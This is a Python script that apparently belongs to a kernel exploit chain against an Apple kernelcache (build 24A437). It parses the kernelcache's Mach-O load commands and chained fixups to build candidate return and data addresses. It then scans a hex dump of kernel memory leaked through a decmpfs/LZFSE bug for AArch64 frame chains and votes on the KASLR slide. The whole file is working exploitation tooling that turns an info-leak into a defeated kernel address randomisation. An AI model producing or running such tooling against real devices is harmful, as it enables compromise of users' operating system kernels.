#!/usr/bin/env python3
"""kaslr_slide_host.py -- host-side kernel KASLR slide voter for the decmpfs/LZFSE leak.

Reads a decompressed 24A437 kernelcache (MH_FILESET) and either:
  * --hex-file FILE : a hex dump of a leaked 64 KiB decmpfs read (4 x 16 KiB
    kernel pages), scans AArch64 frame-record chains (band 0xfffffe) and votes
    with the saved x30 low 32 bits; or
  * --words FILE : one 64-bit hex word per line (e.g. chainDetails ret values);
    votes with each word's low 32 bits; or
  * --slide SLIDE : checks a slide against the candidate set.

Candidate return addresses are every address following a call instruction in
__TEXT_EXEC of the bundled kernelcache. The host only computes; it does not
touch a device.
"""
import argparse, collections, json, struct, sys

KPAGE = 16384
SLIDE_ALIGN = 0x4000
NSLIDES = 1 << 18
BAND = 0xFFFFFE0000000000
KVA_MASK = 0xFFFFFF0000000000
MH_MAGIC_64 = 0xFEEDFACF


def parse_kernelcache(path):
    b = open(path, "rb").read()
    if len(b) < 32:
        raise SystemExit("kernelcache too small")
    magic, cpuid, sub, ft, ncmds, sizeofcmds, flags = struct.unpack_from("<IiiIIII", b, 0)
    if magic != MH_MAGIC_64:
        # allow an IMG4-wrapped payload: find the first Mach-O header
        off = b.find(struct.pack("<I", MH_MAGIC_64))
        if off < 0:
            raise SystemExit("not a Mach-O 64 kernelcache")
        b = b[off:]
        magic, cpuid, sub, ft, ncmds, sizeofcmds, flags = struct.unpack_from("<IiiIIII", b, 0)
    off = 32
    segs = {}
    kern_base = None
    kern_uuid = None
    for _ in range(ncmds):
        if off + 8 > len(b):
            break
        cmd, cs = struct.unpack_from("<II", b, off)
        if cs < 8 or off + cs > len(b):
            break
        if cmd == 0x19:
            name = b[off + 8:off + 24].split(b"\0")[0].decode("latin1")
            vm, vs = struct.unpack_from("<QQ", b, off + 24)
            fo, fs = struct.unpack_from("<QQ", b, off + 40)
            segs[name] = (vm, vs, fo, fs)
        elif cmd == 0x80000035:
            vm, fo = struct.unpack_from("<QQ", b, off + 8)
            eidoff = struct.unpack_from("<I", b, off + 24)[0]
            if eidoff < cs:
                eid = b[off + eidoff:off + cs].split(b"\0")[0].decode("latin1")
                if eid == "com.apple.kernel":
                    kern_base = vm
                    if fo + 32 <= len(b):
                        eh = b[fo:fo + 32]
                        if struct.unpack_from("<I", eh, 0)[0] == MH_MAGIC_64:
                            en = struct.unpack_from("<I", eh, 16)[0]
                            es = struct.unpack_from("<I", eh, 20)[0]
                            body = b[fo + 32:fo + 32 + es]
                            o = 0
                            for _ in range(en):
                                if o + 8 > len(body):
                                    break
                                c2, s2 = struct.unpack_from("<II", body, o)
                                if s2 < 8:
                                    break
                                if c2 == 0x1B and o + 24 <= len(body):
                                    u = body[o + 8:o + 24]
                                    kern_uuid = "%02X%02X%02X%02X-%02X%02X-%02X%02X-%02X%02X-%02X%02X%02X%02X%02X%02X" % tuple(u)
                                o += s2
        off += cs
    if "__TEXT_EXEC" not in segs:
        raise SystemExit("no __TEXT_EXEC")
    return b, segs, kern_base, kern_uuid


def is_call(insn):
    return ((insn & 0xFC000000) == 0x94000000 or
            (insn & 0xFFFFFC1F) == 0xD63F0000 or
            (insn & 0xFFFFFC1F) == 0xD63F081F or
            (insn & 0xFFFFFC1F) == 0xD63F0C1F or
            (insn & 0xFFFFFC00) == 0xD73F0800 or
            (insn & 0xFFFFFC00) == 0xD73F0C00)


def build_candidates(b, segs):
    vm, vs, fo, fs = segs["__TEXT_EXEC"]
    data = b[fo:fo + min(vs, fs)]
    cands = []
    for i in range(0, len(data) - 3, 4):
        insn = struct.unpack_from("<I", data, i)[0]
        if is_call(insn):
            cands.append((vm + i + 4) & 0xFFFFFFFF)
    buckets = collections.defaultdict(list)
    for c in cands:
        buckets[c & (SLIDE_ALIGN - 1)].append(c)
    return cands, buckets


def build_data_candidates(b, segs):
    """Static data-pointer low32 candidates from LC_DYLD_CHAINED_FIXUPS.

    Kernelcache __DATA_CONST/__DATA pointers use
    DYLD_CHAINED_PTR_64_KERNEL_CACHE (format 8): target is a 30-bit offset
    from the primary KC mach-o header (VM_KERNEL_LINK_ADDRESS = __TEXT vmaddr).
    Only cacheLevel 0 chains are followed; PAC-authenticated fixups preserve
    the low 32 bits of the target.
    """
    off = 32
    ncmds = struct.unpack_from("<I", b, 16)[0]
    dataoff = datasize = None
    for _ in range(ncmds):
        if off + 8 > len(b):
            break
        cmd, cs = struct.unpack_from("<II", b, off)
        if cs < 8:
            break
        if cmd == 0x80000034 and off + 16 <= len(b):
            dataoff, datasize = struct.unpack_from("<II", b, off + 8)
            break
        off += cs
    if dataoff is None or not datasize:
        return []
    d = b[dataoff:dataoff + datasize]
    if len(d) < 28:
        return []
    ver, starts_off, imports_off, symbols_off, imports_count, ifmt, sfmt = \
        struct.unpack_from("<IIIIIII", d, 0)
    if starts_off + 4 > len(d):
        return []
    base = segs.get("__TEXT", (0, 0, 0, 0))[0]
    if not base:
        return []
    seg_count = struct.unpack_from("<I", d, starts_off)[0]
    targets = set()
    for si in range(seg_count):
        if starts_off + 8 + 4 * si > len(d):
            break
        so = struct.unpack_from("<I", d, starts_off + 4 + 4 * si)[0]
        if so == 0:
            continue
        basep = starts_off + so
        if basep + 22 > len(d):
            continue
        size, page_size, pointer_format, segment_offset, max_valid, page_count = \
            struct.unpack_from("<IHHQIH", d, basep)
        if pointer_format != 8:
            continue
        if basep + 22 + 2 * page_count > len(d):
            continue
        ps = struct.unpack_from("<%dH" % page_count, d, basep + 22)
        for pi, st in enumerate(ps):
            if st == 0xFFFF or (st & 0x8000):
                continue
            fo = segment_offset + pi * page_size + st
            steps = 0
            while fo + 8 <= len(b) and steps < 10000:
                val = struct.unpack_from("<Q", b, fo)[0]
                target = val & 0x3FFFFFFF
                cache_level = (val >> 30) & 3
                nxt = (val >> 51) & 0xFFF
                if cache_level == 0 and target:
                    targets.add((base + target) & 0xFFFFFFFF)
                steps += 1
                if nxt == 0:
                    break
                fo += nxt * 4
    return sorted(targets)


def vote(words, buckets):
    votes = collections.Counter()
    for w in words:
        lo = w & 0xFFFFFFFF
        if not lo:
            continue
        for c in buckets.get(lo & (SLIDE_ALIGN - 1), ()):
            votes[((lo - c) // SLIDE_ALIGN) & (NSLIDES - 1)] += 1
    return votes


def scan_page(pg, band=BAND):
    if len(pg) < KPAGE:
        pg = pg + b"\0" * (KPAGE - len(pg))
    words = struct.unpack_from("<%dQ" % (KPAGE // 8), pg, 0)
    best_len, best_off = 0, -1
    for o in range(0, KPAGE - 16, 16):
        v = words[o // 8]
        if (v & KVA_MASK) != band:
            continue
        base = v & ~(KPAGE - 1)
        oo, ln = o, 0
        while (v & KVA_MASK) == band and (v & ~(KPAGE - 1)) == base:
            tgt = v & (KPAGE - 1)
            if tgt <= oo or (tgt & 15) or tgt + 8 >= KPAGE:
                break
            ln += 1
            oo = tgt
            v = words[oo // 8]
        if ln > best_len:
            best_len, best_off = ln, o
    if best_len < 3:
        return None
    rets = []
    v = words[best_off // 8]
    base = v & ~(KPAGE - 1)
    oo = best_off
    while True:
        ret = words[(oo + 8) // 8]
        rets.append(ret & 0xFFFFFFFF)
        if (v & KVA_MASK) != band or (v & ~(KPAGE - 1)) != base:
            break
        tgt = v & (KPAGE - 1)
        if tgt <= oo or (tgt & 15) or tgt + 8 >= KPAGE:
            break
        oo = tgt
        v = words[oo // 8]
    return {"len": best_len, "off": best_off, "rets": rets}


def scan_leak(buf, band=BAND):
    pages = []
    for p in range(len(buf) // KPAGE):
        pg = buf[p * KPAGE:(p + 1) * KPAGE]
        r = scan_page(pg, band)
        if r:
            pages.append({"page": p, **r})
    return pages


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("kc")
    ap.add_argument("--hex-file")
    ap.add_argument("--words")
    ap.add_argument("--slide")
    ap.add_argument("--data", action="store_true",
                    help="also vote against __DATA_CONST/__DATA chained-fixup pointer targets")
    ap.add_argument("--band", default="0xfffffe0000000000")
    ap.add_argument("--json", action="store_true")
    a = ap.parse_args()
    b, segs, kern_base, kern_uuid = parse_kernelcache(a.kc)
    cands, buckets = build_candidates(b, segs)
    data_cands = build_data_candidates(b, segs) if a.data else []
    if data_cands:
        all_cands = cands + data_cands
        buckets = collections.defaultdict(list)
        for c in all_cands:
            buckets[c & (SLIDE_ALIGN - 1)].append(c)
        cands = all_cands
    out = {"kernel_uuid": kern_uuid, "kern_base": hex(kern_base or 0),
           "candidate_returns": len(cands), "text_exec": [hex(x) for x in segs["__TEXT_EXEC"]]}
    if a.data:
        out["candidate_data"] = len(data_cands)
    words = []
    if a.hex_file:
        hx = "".join(open(a.hex_file).read().split())
        if hx.startswith("0x"):
            hx = hx[2:]
        buf = bytes.fromhex(hx)
        band = int(a.band, 16)
        pages = scan_leak(buf, band)
        out["chain_pages"] = len(pages)
        out["pages"] = pages
        for pg in pages:
            words.extend(pg["rets"])
    if a.words:
        for line in open(a.words):
            line = line.strip()
            if not line or line.startswith("#"):
                continue
            try:
                words.append(int(line, 16) & 0xFFFFFFFFFFFFFFFF)
            except ValueError:
                pass
    if words:
        votes = vote(words, buckets)
        top = votes.most_common(12)
        out["word_count"] = len(words)
        out["top"] = [{"slide": hex(k * SLIDE_ALIGN), "votes": n,
                       "runtime_text_exec": hex((segs["__TEXT_EXEC"][0] + k * SLIDE_ALIGN) & 0xFFFFFFFFFFFFFFFF)}
                      for k, n in top]
        if top:
            out["best_slide"] = hex(top[0][0] * SLIDE_ALIGN)
            out["best_votes"] = top[0][1]
            out["runner_up_votes"] = top[1][1] if len(top) > 1 else 0
    if a.slide:
        sl = int(a.slide, 16)
        idx = (sl // SLIDE_ALIGN) & (NSLIDES - 1)
        out["slide"] = hex(sl)
        out["slide_votes"] = vote(words, buckets).get(idx, 0) if words else None
    if a.json:
        print(json.dumps(out, indent=1))
    else:
        for k, v in out.items():
            print("%s: %s" % (k, v))


if __name__ == "__main__":
    main()
